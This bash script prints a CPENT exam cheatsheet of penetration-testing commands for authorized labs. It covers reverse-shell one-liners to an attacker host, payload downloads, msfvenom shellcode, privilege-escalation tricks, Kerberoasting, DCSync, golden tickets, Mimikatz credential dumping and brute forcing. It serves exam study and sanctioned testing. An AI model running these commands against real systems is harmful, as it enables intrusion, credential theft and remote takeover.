#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Quick Reference Cheatsheet
#
# Usage:
#   ./cheatsheet.sh [section]
#
# Sections: recon | privesc | pivot | ad | binary | iot |
#           web | shells | transfer | creds | report | all
#
# Prints essential commands for every CPENT exam scenario.
# Authorized lab/assessment environments only.
# ============================================================

set -u

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; RED='\033[0;31m'; MAGENTA='\033[0;35m'; NC='\033[0m'

banner() {
    echo -e "${CYAN}"
    echo "╔══════════════════════════════════════════════════════════╗"
    echo "║          CPENT EXAM QUICK REFERENCE CHEATSHEET          ║"
    echo "║                5 Ranges • 25 Sections                   ║"
    echo "╚══════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
}

section() { echo -e "\n${MAGENTA}━━━ $1 ━━━${NC}\n"; }
sub()     { echo -e "  ${GREEN}▸ $1${NC}"; }
cmd()     { echo -e "    ${YELLOW}\$ ${NC}$1"; }
note()    { echo -e "    ${BLUE}→ ${NC}$1"; }
warn()    { echo -e "  ${RED}⚠ $1${NC}"; }

show_recon() {
    section "RECON / SCANNING / ENUMERATION"
    sub "Host discovery"
    cmd "nmap -sn 10.10.10.0/24 -oN hosts.txt"
    sub "Full TCP port scan"
    cmd "nmap -p- --min-rate 2000 -T4 <IP> -oN allports.txt"
    sub "Service/version detection"
    cmd "nmap -sC -sV -p <PORTS> <IP> -oN services.txt"
    sub "Vuln scan"
    cmd "nmap --script 'smb-vuln-*' -p445 <IP>"
    sub "UDP top ports"
    cmd "nmap -sU --top-ports 50 <IP>"
    sub "SMB enum"
    cmd "enum4linux-ng -A <IP>"
    cmd "smbmap -H <IP> ; crackmapexec smb <IP> -u '' -p ''"
    sub "SNMP"
    cmd "snmpwalk -v2c -c public <IP>"
    sub "Web dirs"
    cmd "gobuster dir -u http://<IP> -w directory-list-2.3-medium.txt -x php,html,txt"
    echo
    warn "FIRST THING on every shell: ip a ; ip route ; arp -a"
    warn "Windows: ipconfig /all ; route print ; arp -a"
}

show_privesc() {
    section "PRIVILEGE ESCALATION"
    sub "Linux quick checks"
    cmd "id ; sudo -l ; uname -a ; cat /etc/os-release"
    cmd "find / -perm -4000 -type f 2>/dev/null              # SUID"
    cmd "getcap -r / 2>/dev/null                             # capabilities"
    cmd "cat /etc/crontab ; ls -la /etc/cron.*               # cron"
    cmd "ss -tulpen                                          # local services"
    cmd "grep -rIl 'password' /var/www /home /opt 2>/dev/null"
    cmd "./linpeas.sh -a"
    echo
    sub "Linux common wins"
    note "sudo GTFOBins: sudo -l → sudo find . -exec /bin/sh \\;"
    note "SUID GTFOBins: /usr/bin/find . -exec /bin/sh -p \\;"
    note "Capabilities: python3 -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'"
    note "Writable cron/PATH hijack"
    echo
    sub "Windows quick checks"
    cmd "whoami /priv & whoami /groups & systeminfo"
    cmd ".\\winPEASx64.exe"
    cmd "powershell -ep bypass \". .\\PowerUp.ps1; Invoke-AllChecks\""
    echo
    sub "Windows common wins"
    note "SeImpersonatePrivilege → PrintSpoofer.exe -i -c cmd"
    note "Unquoted service path with writable dir"
    note "Weak service perms → sc config <svc> binPath= 'cmd /c ...'"
    note "AlwaysInstallElevated → msfvenom MSI"
    note "Stored creds: cmdkey /list, unattend.xml, AutoLogon registry"
}

show_pivot() {
    section "PIVOTING (THE exam differentiator)"
    sub "SSH dynamic SOCKS"
    cmd "ssh -fN -D 1080 user@PIVOT"
    cmd "proxychains nmap -sT -Pn -p 445,3389,80 <INTERNAL>"
    sub "SSH local forward"
    cmd "ssh -N -L 4445:<INTERNAL>:445 user@PIVOT"
    sub "SSH remote forward (catch internal reverse shell)"
    cmd "ssh -N -R 4444:127.0.0.1:4444 user@PIVOT"
    sub "SSH ProxyJump (double pivot)"
    cmd "ssh -J user@PIVOT1 -D 1081 user@PIVOT2"
    sub "Chisel reverse SOCKS (most reliable)"
    cmd "# ATTACKER: chisel server -p 443 --reverse"
    cmd "# PIVOT:    chisel client <ATTACKER>:443 R:socks"
    sub "Meterpreter autoroute"
    cmd "run autoroute -s 172.16.20.0/24 ; background"
    cmd "use auxiliary/server/socks_proxy ; set SRVPORT 1080 ; run"
    sub "Socat/netsh"
    cmd "socat TCP-LISTEN:445,fork TCP:<INTERNAL>:445"
    cmd "netsh interface portproxy add v4tov4 listenport=8888 connectaddress=<INTERNAL> connectport=80"
    echo
    warn "nmap over SOCKS MUST use: -sT -Pn (no SYN, no ping)"
    warn "Set LHOST to pivot's INTERNAL NIC for reverse shells"
    warn "Test tunnel first: proxychains curl http://<INTERNAL>"
}

show_ad() {
    section "ACTIVE DIRECTORY"
    sub "Recon"
    cmd "proxychains bloodhound-python -u user -p 'pass' -d lab.com -c all -ns <DC>"
    cmd "proxychains crackmapexec smb <DC> -u user -p pass --users --groups --pass-pol"
    cmd "proxychains ldapdomaindump -u 'lab\\user' -p 'pass' <DC>"
    sub "Kerberoasting"
    cmd "proxychains GetUserSPNs.py lab.com/user:'pass' -dc-ip <DC> -request"
    cmd "hashcat -m 13100 tgs.hash rockyou.txt"
    sub "AS-REP roasting"
    cmd "proxychains GetNPUsers.py lab.com/ -usersfile users.txt -no-pass -dc-ip <DC>"
    cmd "hashcat -m 18200 asrep.hash rockyou.txt"
    sub "Pass-the-Hash"
    cmd "proxychains psexec.py -hashes :<NTLM> lab.com/admin@<TARGET>"
    cmd "proxychains evil-winrm -i <TARGET> -u admin -H <NTLM>"
    sub "DCSync"
    cmd "proxychains secretsdump.py lab.com/admin:'pass'@<DC> -just-dc"
    sub "Golden Ticket"
    cmd "mimikatz # kerberos::golden /user:Administrator /domain:lab.com /sid:<SID> /krbtgt:<HASH> /ptt"
}

show_binary() {
    section "BINARY EXPLOITATION"
    sub "Offset"
    cmd "msf-pattern_create -l 2000"
    cmd "msf-pattern_offset -l 2000 -q <EIP>"
    sub "Bad chars"
    note "Send \\x01-\\xff, diff in debugger, drop mangled bytes"
    sub "JMP ESP"
    cmd "!mona modules ; !mona find -s '\\xff\\xe4' -m <module>"
    sub "Shellcode"
    cmd "msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=443 -f python -b '\\x00\\x0a\\x0d' EXITFUNC=thread -v sc"
    sub "Exploit shape"
    note "payload = b'A'*OFFSET + JMP_ESP(LE) + b'\\x90'*16 + shellcode"
    sub "ROP (if NX/DEP on)"
    cmd "ROPgadget --binary ./bin --ropchain"
}

show_iot() {
    section "IoT RANGE"
    sub "IoT port scan"
    cmd "nmap -sV -p 23,80,443,554,1883,1900,5683,502 <DEVICE>"
    sub "Firmware extraction"
    cmd "binwalk -e firmware.bin"
    cmd "find _firmware.bin.extracted -name '*.conf' -o -name 'shadow' -o -name 'passwd'"
    cmd "grep -rIn 'password\\|admin\\|api_key\\|token' squashfs-root/"
    cmd "strings firmware.bin | grep -i 'passwd\\|telnet\\|http\\|key'"
    sub "Emulation"
    cmd "qemu-arm -L squashfs-root ./squashfs-root/usr/bin/<binary>"
    echo
    note "Common wins: default creds, hardcoded secrets, command injection in web UI"
}

show_web() {
    section "WEB RANGE"
    sub "Fingerprint"
    cmd "whatweb http://<WEB>"
    cmd "gobuster dir -u http://<WEB> -w directory-list-2.3-medium.txt -x php,txt"
    sub "WordPress"
    cmd "wpscan --url http://<WEB> --enumerate u,vp"
    cmd "wpscan --url http://<WEB> -U admin -P rockyou.txt"
    sub "SQLi"
    cmd "sqlmap -u 'http://<WEB>/page?id=1' --batch --dbs"
    cmd "sqlmap -u 'http://<WEB>/page?id=1' --os-shell"
    echo
    note "Web → shell → check second NIC (ip a) → PIVOT INWARD"
    note "This is the intended CPENT path: web DMZ → internal AD range"
}

show_shells() {
    section "REVERSE SHELLS"
    sub "Bash"
    cmd "bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"
    sub "Python"
    cmd "python3 -c 'import os,socket,subprocess;s=socket.socket();s.connect((\"<LHOST>\",<LPORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"
    sub "Netcat"
    cmd "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <LHOST> <LPORT> >/tmp/f"
    sub "PowerShell"
    cmd "powershell -nop -c \"\$c=New-Object Net.Sockets.TCPClient('<LHOST>',<LPORT>);\$s=\$c.GetStream();[byte[]]\$b=0..65535|%{0};while((\$i=\$s.Read(\$b,0,\$b.Length))-ne 0){\$d=(New-Object Text.ASCIIEncoding).GetString(\$b,0,\$i);\$r=(iex \$d 2>&1|Out-String);\$s.Write(([text.encoding]::ASCII).GetBytes(\$r),0,\$r.Length)}\""
    sub "Shell upgrade"
    cmd "python3 -c 'import pty;pty.spawn(\"/bin/bash\")' ; # Ctrl+Z ; stty raw -echo; fg"
    sub "Listener"
    cmd "nc -lvnp <LPORT>"
}

show_transfer() {
    section "FILE TRANSFER"
    sub "Serve"
    cmd "python3 -m http.server 80"
    cmd "impacket-smbserver share . -smb2support"
    sub "Download (Linux)"
    cmd "wget http://<LHOST>/file -O /tmp/file"
    cmd "curl http://<LHOST>/file -o /tmp/file"
    sub "Download (Windows)"
    cmd "certutil -urlcache -split -f http://<LHOST>/file C:\\Temp\\file.exe"
    cmd "powershell -c \"(New-Object Net.WebClient).DownloadFile('http://<LHOST>/file','C:\\Temp\\file.exe')\""
    cmd "copy \\\\<LHOST>\\share\\file.exe C:\\Temp\\"
}

show_creds() {
    section "CREDENTIAL ATTACKS"
    sub "Hydra brute force"
    cmd "hydra -l admin -P rockyou.txt <IP> ssh"
    cmd "hydra -l admin -P rockyou.txt <IP> ftp"
    cmd "hydra -l admin -P rockyou.txt <IP> rdp"
    cmd "hydra -l sa -P rockyou.txt <IP> mssql"
    sub "Hashcat modes"
    note "1000=NTLM  13100=TGS-REP  18200=AS-REP  5600=NTLMv2  3000=LM"
    sub "Mimikatz"
    cmd "privilege::debug ; sekurlsa::logonpasswords ; lsadump::sam"
}

show_report() {
    section "REPORTING STRUCTURE"
    note "1. Executive Summary — business risk (non-technical)"
    note "2. Scope & Methodology — ranges, timeframe, approach"
    note "3. Findings — per finding: Title, Severity, Host, Evidence, Steps, Remediation"
    note "4. Attack Narrative — chained path with network diagram"
    note "5. Remediation Summary — prioritized fixes"
    note "6. Appendices — command output, tool versions, host/subnet map"
    echo
    warn "Screenshot EVERY success as it happens — cannot re-pop after clock stops"
    warn "The attack narrative + network diagram is where pivoting scores"
}

usage() {
    banner
    echo "Usage: $0 [section]"
    echo
    echo "  recon     Scanning & enumeration"
    echo "  privesc   Privilege escalation (Linux + Windows)"
    echo "  pivot     Pivoting & tunneling"
    echo "  ad        Active Directory attacks"
    echo "  binary    Buffer overflow / exploit dev"
    echo "  iot       IoT / firmware analysis"
    echo "  web       Web application attacks"
    echo "  shells    Reverse shell one-liners"
    echo "  transfer  File transfer methods"
    echo "  creds     Credential attacks"
    echo "  report    Reporting structure"
    echo "  all       Print everything"
    echo
}

main() {
    banner
    case "${1:-all}" in
        recon)    show_recon ;;
        privesc)  show_privesc ;;
        pivot)    show_pivot ;;
        ad)       show_ad ;;
        binary)   show_binary ;;
        iot)      show_iot ;;
        web)      show_web ;;
        shells)   show_shells ;;
        transfer) show_transfer ;;
        creds)    show_creds ;;
        report)   show_report ;;
        all)
            show_recon; show_privesc; show_pivot; show_ad
            show_binary; show_iot; show_web; show_shells
            show_transfer; show_creds; show_report
            ;;
        *) usage; exit 1 ;;
    esac
}

main "$@"
